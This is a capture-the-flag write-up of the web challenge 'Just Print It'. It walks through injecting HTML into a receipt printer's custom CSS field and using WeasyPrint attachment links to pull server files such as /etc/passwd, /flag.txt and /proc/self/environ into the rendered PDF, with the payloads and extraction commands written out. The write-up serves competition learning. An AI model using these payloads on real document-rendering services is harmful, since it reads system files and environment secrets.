---
title: Capture ITS Flag WriteUp
date: 2026-12-06
description: Only managed to solve one web challenge.
event: Capture ITS Flag
team: Scientist reveal the bruh
tags:
  - web
featured: true
published: true
---

## Web - Just Print It

![Just Print It challenge overview](/assets/images/cif/Pasted%20image%2020261206091358.png)

### Analisis

![Receipt printer interface with the custom CSS field](/assets/images/cif/Pasted%20image%2020261206093030.png)

At first glance it looks like it's a normal receipt printer and at first i suspected the vuln was in the custom css feature, and how we can somehow use a webhook to access the main server, but it turns out the vuln actually comes from how the receipt is actually made.

The first breakthrough is when i inspected the response header, sending that to the AI results on them suspecting that it's a WeasyPrint challenge, further verification by running the command:

```bash
strings struk-*.pdf | grep -ai 'weasy'
```

![PDF producer identified as WeasyPrint 60.0](/assets/images/cif/Pasted%20image%2020261206095853.png)

We'll see that the AI's suspicion is true. With the knowledge (that can be seen in the AI chat messages) that the site allows HTML Injection into the server, the path to flag is now clear. The short overview of the challenge is:

> [!tldr] Path to the flag
> 1. Discover HTML/CSS injection into server-side HTML.
> 2. Discover the PDF producer is WeasyPrint 60.0.
> 3. Use `<link rel="attachment" href="file://...">` to embed server files in the PDF.
> 4. Extract the embedded files and read the flag.

### Alasan Metode

As i've explained before, because of multiple findings, that being:

1. Finding out that the receipt printer with its custom css feature is vulnerable to HTML Injection (This is because the CSS I type gets dropped straight into the receipt's HTML).
2. The receipt is actually being rendered into a PDF on the server, not in the browser (This is because the response header came back as a PDF file).
3. The finding that the producer of the PDF is WeasyPrint 60.0. This is important because WeasyPrint supports `rel="attachment"`, which means if i were to add `<link rel="attachment" href="file:///flag.txt">`, i'm basically telling WeasyPrint to go read `/flag.txt` and staple it to the PDF.

### Langkah Penyelesaian

#### 1. Inspect the print response

Probe the print button, discover that it came back as a PDF file & that the producer is WeasyPrint. (To be honest with you, i didn't know that you can see that the producer was WeasyPrint if you were to use BurpSuite to see the server response. I was way too lazy and ended up using only the network tab in the DevTools / Inspect element tab thingy.)

![Inspecting the print request in the browser's Network tab](/assets/images/cif/Pasted%20image%2020261206143752.png)

#### 2. Validate the PDF producer

Validate that the producer is WeasyPrint using the command:

```bash
strings struk-*.pdf | grep -ai 'weasy'
```

![WeasyPrint producer verification using strings](/assets/images/cif/Pasted%20image%2020261206095853.png)

#### 3. Confirm HTML injection

Break out of the `<style>` block with a test payload:

```html
</style><div style="font-size:20pt;color:red;font-weight:bold">BREAKOUT-OK</div><style>
```

![BREAKOUT-OK confirms the HTML injection](/assets/images/cif/Pasted%20image%2020261206142639.png)

#### 4. Read local files through PDF attachments

Weaponize the HTML injection into a local file read:

```html
</style>
<link rel="attachment" href="file:///etc/passwd">
<link rel="attachment" href="file:///flag.txt">
<link rel="attachment" href="file:///flag">
<link rel="attachment" href="file:///app/flag.txt">
<link rel="attachment" href="file:///proc/self/environ">
<!--
-->
```

![Local file attachment payload submitted to the receipt printer](/assets/images/cif/Pasted%20image%2020261206144538.png)

#### 5. Extract the embedded files

Extract the embedded files from the downloaded PDF and read them:

```bash
# 1. List what got embedded (confirms the file read worked)
pdfdetach -list struk-*.pdf

# 2. Pull all embedded files out into the current folder
pdfdetach -saveall struk-*.pdf

# 3. Read them
cat flag.txt
cat flag
cat passwd
cat environ | tr '\0' '\n'    # /proc/self/environ is null-separated, this makes it readable
```

![Extracting the embedded files from the downloaded PDF](/Screenshot%202026-12-05%20130914.png)

### Bukti Pendukung

#### HTML injection discovery

![HTML injection confirmed in the rendered receipt](/assets/images/cif/Pasted%20image%2020261206142639.png)

#### Receipt producer identification

![The receipt PDF identifies WeasyPrint as its producer](/assets/images/cif/Pasted%20image%2020261206095853.png)

#### PDF contents verification

![Verification of the files embedded in the PDF](/assets/images/cif/Pasted%20image%2020261206144734.png)

### AI Source

[AI conversation used during the challenge](https://arilo.id/s/1a8e598a-0b99-494e-a537-d87fdf3b8f97)

### Solver Script

None were used but i guess this can be the solver script for the whole challenge:

```bash
pdfdetach -list struk-*.pdf      # list the attachments WeasyPrint embedded
pdfdetach -saveall struk-*.pdf   # save them all to the current directory
cat flag.txt                   # read the flag (or app.py / environ, etc.)
```

---

Please give us the certificates, no anulir please, if there's any question about our legitimacy then feel free to contact us. Or just me really (@rocksfvcker).
